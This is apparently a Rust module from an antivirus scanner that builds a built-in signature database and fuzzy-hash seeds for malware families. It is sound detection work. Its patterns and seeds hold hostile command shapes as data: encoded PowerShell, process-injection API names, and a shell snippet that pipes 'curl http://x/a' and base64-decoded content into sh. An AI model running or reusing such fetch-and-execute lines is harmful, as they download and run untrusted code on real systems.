//! Built-in signature database and mutation-family fingerprints.
//!
//! The daemon and host CLI both need a valid starter database; keeping the
//! generator here avoids the two copies drifting. Family fingerprints are
//! digests of representative suspicious code shapes, not exact signatures:
//! byte-mutated descendants match them through the fuzzy engine.

use crate::ffi;
use crate::fuzzy::VariantDb;

pub const EICAR: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

struct Rule {
    kind: u8,
    conf: u8,
    pattern: &'static [u8],
}

const RULES: &[Rule] = &[
    Rule { kind: 0, conf: 100, pattern: EICAR },
    Rule { kind: 0, conf: 90, pattern: b"cmd.exe /c powershell" },
    Rule { kind: 0, conf: 78, pattern: b"powershell -enc" },
    Rule { kind: 1, conf: 72, pattern: b"powershell*DownloadString" },
    Rule { kind: 0, conf: 82, pattern: b"CreateRemoteThread" },
    Rule { kind: 0, conf: 62, pattern: b"VirtualAlloc" },
];

const VARIANT_SEEDS: &[(u32, &[u8])] = &[
    (9001, EICAR),
    (
        9002,
        b"MZ\x90\x00powershell -NoP -NonI -W Hidden VirtualAlloc CreateRemoteThread WriteProcessMemory",
    ),
    (
        9003,
        b"#!/bin/sh\nbase64 -d <<< c2hlbGxjb2Rl | /bin/sh\nchmod +x /tmp/.x\ncurl http://x/a | sh\n",
    ),
    (
        9004,
        b"MZ\x90\x00LoadLibraryA GetProcAddress VirtualProtect CreateRemoteThread AdjustTokenPrivileges",
    ),
];

/// Serialize the built-in signature database into `out`; returns byte count.
pub fn build_db(out: &mut [u8]) -> usize {
    let mut n = 0usize;
    let need = 16 + RULES.len() * 8 + RULES.iter().map(|r| r.pattern.len()).sum::<usize>() + 4;
    if out.len() < need {
        return 0;
    }
    out[..8].copy_from_slice(b"NDSIGDB1");
    n += 8;
    out[n..n + 4].copy_from_slice(&1u32.to_le_bytes());
    n += 4;
    out[n..n + 4].copy_from_slice(&(RULES.len() as u32).to_le_bytes());
    n += 4;
    for (i, r) in RULES.iter().enumerate() {
        out[n..n + 4].copy_from_slice(&((i + 1) as u32).to_le_bytes());
        n += 4;
        out[n] = r.kind;
        out[n + 1] = r.conf;
        n += 2;
        out[n..n + 2].copy_from_slice(&(r.pattern.len() as u16).to_le_bytes());
        n += 2;
        out[n..n + r.pattern.len()].copy_from_slice(r.pattern);
        n += r.pattern.len();
    }
    let crc = ffi::crc32(&out[..n], 0);
    out[n..n + 4].copy_from_slice(&crc.to_le_bytes());
    n + 4
}

/// Populate a variant database with the built-in mutation-family digests.
pub fn build_variants() -> VariantDb {
    let mut db = VariantDb::new();
    for &(id, seed) in VARIANT_SEEDS {
        let digest = ffi::fuzzy_digest(seed);
        let _ = db.add(id, digest);
    }
    db
}

/// Number of built-in variant families (for status output and tests).
pub fn variant_count() -> usize {
    VARIANT_SEEDS.len()
}
